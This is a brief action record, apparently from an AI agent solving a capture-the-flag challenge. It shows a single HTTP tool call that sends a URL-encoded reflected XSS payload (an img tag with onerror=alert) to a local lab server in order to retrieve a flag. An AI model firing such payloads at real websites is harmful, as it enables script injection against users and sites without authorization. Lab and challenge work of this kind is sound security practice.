# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"构造 alert('XSS') 并在真实服务端校验链路中触发，获取 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag{","packet":"GET /page?name=1%3E%3Cimg%20src%3Dx%20onerror%3Dalert(%22XSS%22)%3E HTTP/1.1\r\nHost: 127.0.0.1:33078\r\n\r\n","timeout":20},"identifier":"http_trigger_xss_flag"}
```

